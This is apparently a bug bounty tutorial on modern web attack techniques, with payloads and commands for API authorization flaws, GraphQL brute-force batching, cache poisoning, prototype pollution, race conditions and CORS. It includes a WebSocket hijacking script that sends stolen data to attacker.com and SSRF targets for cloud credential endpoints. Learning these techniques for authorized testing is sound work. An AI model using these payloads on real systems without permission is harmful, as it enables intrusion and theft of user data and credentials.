# Modern Web Attack Techniques for Bug Bounty

Attack classes that pay well and have fewer duplicates than classic XSS/SQLi. These target modern application architectures that most hunters overlook.

---

## API Security (Where the Money Is)

Modern applications are API-first. The web UI is just a wrapper around API calls. Hunt the API, not the HTML.

### Finding API endpoints

```bash
# Extract from JavaScript
curl -s https://target.com | grep -oE 'src="[^"]*\.js"' | while read js; do
  curl -s "https://target.com$js" | grep -oE '"/(api|v[0-9])/[a-zA-Z0-9/_-]+"'
done | sort -u

# Check for API documentation
ffuf -u https://target.com/FUZZ -w api_docs_wordlist.txt
# Common paths: /swagger, /api-docs, /openapi.json, /graphql, /docs, /_debug
```

### BOLA (Broken Object-Level Authorization) — The #1 API vulnerability

Every API endpoint that returns user-specific data is a potential BOLA. It's just IDOR but for APIs, and it's everywhere.

**Testing pattern:**
1. Create Account A and Account B
2. Use Account A to create resources (documents, settings, profiles)
3. Copy every API request that includes an object ID
4. Replace Account A's auth token with Account B's
5. If Account B can access Account A's resources → BOLA

**High-value targets for BOLA:**
- `/api/users/{id}/documents` — personal documents
- `/api/orders/{id}` — order details with payment info
- `/api/messages/{id}` — private messages
- `/api/settings/{id}` — account settings (may allow modification)

**Report as:** IDOR if read-only access, IDOR with write if modification possible. Always demonstrate with two accounts.

### Mass Assignment

When APIs accept more fields than they should, allowing you to set privileged attributes.

```json
// Normal profile update
PUT /api/users/me
{"name": "John", "bio": "Hello"}

// Try adding privileged fields
PUT /api/users/me
{"name": "John", "bio": "Hello", "role": "admin", "is_admin": true,
 "credits": 99999, "plan": "enterprise", "verified": true}
```

**How to find the right field names:**
- Read API docs / Swagger
- Check JavaScript source for object models
- Look at API responses — the fields returned are likely the fields accepted
- Try framework defaults: `role`, `admin`, `is_staff`, `permissions`, `group_id`

### GraphQL

**Introspection (first thing to try):**
```graphql
{__schema{types{name,fields{name,args{name,type{name}}}}}}
```

If disabled, try:
- Suggestions in error messages (send invalid field, check error for "did you mean...")
- Common query names: `user`, `users`, `me`, `admin`, `settings`, `orders`

**Batching for rate limit bypass:**
```json
[
  {"query": "mutation { login(email:\"admin@target.com\", password:\"pass1\") { token }}"},
  {"query": "mutation { login(email:\"admin@target.com\", password:\"pass2\") { token }}"},
  {"query": "mutation { login(email:\"admin@target.com\", password:\"pass3\") { token }}"}
]
```
Send 100 login attempts in one request. If no batch limit → brute-force login.

**Authorization bypass via alternative paths:**
- Direct query: `{ user(id: 123) { email ssn } }` — might be blocked
- Via relationship: `{ organization(id: 1) { members { email ssn } } }` — might not be checked

---

## HTTP Request Smuggling

Hard to find, hard to duplicate, pays very well. Exploits differences between how the front-end proxy and back-end server parse HTTP requests.

**When to suspect smuggling is possible:**
- Target uses a CDN or reverse proxy (Cloudflare, Akamai, AWS ALB, nginx → backend)
- Different response behavior with `Transfer-Encoding` vs `Content-Length`

**Quick detection (safe):**
```bash
# Use the smuggler tool for automated detection
python3 smuggler.py -u https://target.com

# Or use Burp's HTTP Request Smuggler extension
```

**Impact is almost always Critical:**
- Cache poisoning → XSS for all users
- Request hijacking → steal other users' requests
- WAF bypass → bypass all security controls

**Report tip:** Always include clear reproduction steps with raw requests. Triagers struggle with smuggling reports that aren't crystal clear.

---

## Web Cache Poisoning

If the target uses caching (CDN, Varnish, nginx cache), you can potentially serve malicious content to other users.

**Detection workflow:**
1. Add cache-buster to avoid affecting real users: `?cb=randomstring`
2. Send request with unkeyed header: `X-Forwarded-Host: evil.com`
3. Check if the header value appears in the response
4. Remove the header, request same URL — if malicious value is still in response, it's cached

**Common unkeyed inputs to try:**
- `X-Forwarded-Host` / `X-Host` — reflected in URLs, script sources
- `X-Forwarded-Scheme` — can force HTTP → redirect loop
- `X-Original-URL` / `X-Rewrite-URL` — path override
- `X-Forwarded-Port` — reflected in links

**Tool:** Param Miner (Burp extension) — automatically discovers unkeyed inputs.

---

## Subdomain Takeover

Easy to find with automation, easy to report, medium bounty. Low-hanging fruit that still pays.

```bash
# Automated detection
subjack -w subdomains.txt -t 100 -timeout 30 -o takeover_results.txt
nuclei -t takeovers/ -l subdomains.txt
```

**Before reporting:**
1. Verify the CNAME is dangling (service doesn't exist)
2. Actually claim the subdomain on the service (prove it)
3. Host a benign proof page (e.g., "This subdomain was claimed as part of a bug bounty")
4. Screenshot everything

**Services to watch:** AWS S3, GitHub Pages, Heroku, Shopify, Azure, Fastly, Netlify

---

## Prototype Pollution (JavaScript targets)

Client-side and server-side. Increasingly common in Node.js applications.

**Client-side detection:**
```
https://target.com/page?__proto__[testprop]=testvalue
```
Then check in browser console: `({}).testprop` — if it returns "testvalue", it's polluted.

**Server-side (in JSON body):**
```json
{"__proto__": {"isAdmin": true}}
{"constructor": {"prototype": {"isAdmin": true}}}
```

**Where to look:** Any endpoint that merges user-supplied JSON into objects (profile settings, preferences, configurations).

**Chaining:** Prototype pollution alone is often Low/Medium. Chain it to XSS (client-side) or RCE (server-side) for Critical.

---

## WebSocket Testing

Often overlooked because automated tools don't test them well.

**Cross-Site WebSocket Hijacking (CSWSH):**
If the WebSocket handshake doesn't validate the Origin header, an attacker's page can connect:
```html
<script>
var ws = new WebSocket("wss://target.com/ws");
ws.onmessage = function(e) {
  fetch("https://attacker.com/steal?data=" + e.data);
};
</script>
```

**Injection through WebSocket:**
- Send XSS payloads through WS messages
- Send SQLi payloads if WS messages hit a database
- Check if authentication persists (or can be bypassed) after initial WS handshake

---

## Race Conditions

Hard to automate, but they exist everywhere resources are limited.

**What to test:**
- Apply same coupon code simultaneously
- Redeem same gift card in parallel
- Like/upvote the same item multiple times
- Transfer money and spend it simultaneously
- Claim free trial multiple times in parallel

**How to test:**
```python
# Turbo Intruder (Burp extension) — best for race conditions
# Or use this pattern with curl:
for i in $(seq 1 20); do
  curl -X POST https://target.com/api/redeem \
    -H "Authorization: Bearer TOKEN" \
    -d '{"code": "DISCOUNT50"}' &
done
wait
```

**Report tip:** Include exact timing. Show that sending N requests in <100ms results in the code being applied N times.

---

## CORS Misconfiguration

Still very common. Check every API endpoint.

```bash
# Test reflected origin
curl -s -I -H "Origin: https://evil.com" https://target.com/api/user | grep -i access-control

# If it reflects: Access-Control-Allow-Origin: https://evil.com
# AND has: Access-Control-Allow-Credentials: true
# → Vulnerable. Any website can read authenticated API responses.
```

**Escalation:**
- If `null` origin is allowed → iframe sandbox bypass
- If subdomain wildcard → find XSS on any subdomain, chain to CORS bypass
- If only specific subdomains → check those subdomains for takeover

---

## Cloud Misconfigurations

### S3 Buckets
```bash
# List (read access)
aws s3 ls s3://target-bucket --no-sign-request
# Write (more severe)
aws s3 cp test.txt s3://target-bucket/test.txt --no-sign-request
```
Common bucket naming: `target-backup`, `target-assets`, `target-uploads`, `target-dev`

### Azure Blob Storage
```
https://<account>.blob.core.windows.net/<container>?restype=container&comp=list
```

### Exposed Cloud Metadata via SSRF
If you find SSRF, always try cloud metadata endpoints:
- AWS: `http://169.254.169.254/latest/meta-data/iam/security-credentials/`
- GCP: `http://metadata.google.internal/computeMetadata/v1/` (needs header)
- Azure: `http://169.254.169.254/metadata/instance?api-version=2021-02-01` (needs header)
